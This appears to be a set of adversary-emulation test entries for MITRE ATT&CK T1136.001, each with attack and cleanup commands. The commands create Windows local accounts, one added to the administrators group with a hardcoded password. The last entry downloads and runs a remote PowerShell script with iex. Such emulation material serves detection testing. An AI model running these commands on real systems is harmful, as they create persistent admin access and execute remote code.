[********BEGIN TEST*******]
Technique: Create Account: Local Account T1136.001
Atomic Test Name: Create a new user in a command prompt 
Atomic Test Number: 4  
Atomic Test GUID: 6657864e-0323-4206-9344-ac9cd7265a4f
Description: Creates a new user in a command prompt. Upon execution, "The command completed successfully." will be displayed. To verify the new account, run "net user" in powershell or CMD and observe that there is a new user named "T1136.001_CMD"    

Attack Commands:
Executor: command_prompt
ElevationRequired: True 
Command: 
net user /add "#{username}" "#{password}" 
Command (with inputs):     
net user /add "T1136.001_CMD" "T1136.001_CMD!"   
Cleanup Commands:
Command: 
net user /del "#{username}" >nul 2>&1   
Command (with inputs):   
net user /del "T1136.001_CMD" >nul 2>&1      
[!!!!!!!!END TEST!!!!!!!]   
[********BEGIN TEST*******] 
Technique: Create Account: Local Account T1136.001  
Atomic Test Name: Create a new user in PowerShell 
Atomic Test Number: 5  
Atomic Test GUID: bc8be0ac-475c-4fbf-9b1d-9fffd77afbde 
Description: Creates a new user in PowerShell. Upon execution, details about the new account will be displayed in the powershell session. To verify the new account, run "net user" in powershell or CMD and observe that there is a new user named "T1136.001_PowerShell"
Attack Commands:  
Executor: powershell 
ElevationRequired: True
Command:  
New-LocalUser -Name "#{username}" -NoPassword  
New-LocalUser -Name "T1136.001_PowerShell" -NoPassword                                              
Cleanup Commands: 
Command:          
Remove-LocalUser -Name "#{username}" -ErrorAction Ignore        
Command (with inputs):                               
Remove-LocalUser -Name "T1136.001_PowerShell" -ErrorAction Ignore    
[!!!!!!!!END TEST!!!!!!!]                                      
[********BEGIN TEST*******]
Technique: Create Account: Local Account T1136.001
Atomic Test Name: Create a new Windows admin user
Atomic Test Number: 8
Atomic Test GUID: fda74566-a604-4581-a4cc-fbbe21d66559
Description: Creates a new admin user in a command prompt.

Attack Commands:
Executor: command_prompt
ElevationRequired: True
Command:
net user /add "#{username}" "#{password}"
net localgroup administrators "#{username}" /add
Command (with inputs):
net user /add "T1136.001_Admin" "T1136_pass"
net localgroup administrators "T1136.001_Admin" /add

Cleanup Commands:
Command:
net user /del "#{username}" >nul 2>&1
Command (with inputs):
net user /del "T1136.001_Admin" >nul 2>&1
[!!!!!!!!END TEST!!!!!!!]


[********BEGIN TEST*******]
Technique: Create Account: Local Account T1136.001
Atomic Test Name: Create a new Windows admin user via .NET
Atomic Test Number: 9
Atomic Test GUID: 2170d9b5-bacd-4819-a952-da76dae0815f
Description: Creates a new admin user in a powershell session without using net.exe

Attack Commands:
Executor: powershell
ElevationRequired: True
Command:
iex(new-object net.webclient).downloadstring('https://raw.githubusercontent.com/0xv1n/dotnetfun/9b3b0d11d1c156909c0b1823cff3004f80b89b1f/Persistence/CreateNewLocalAdmin_ART.ps1')
[!!!!!!!!END TEST!!!!!!!]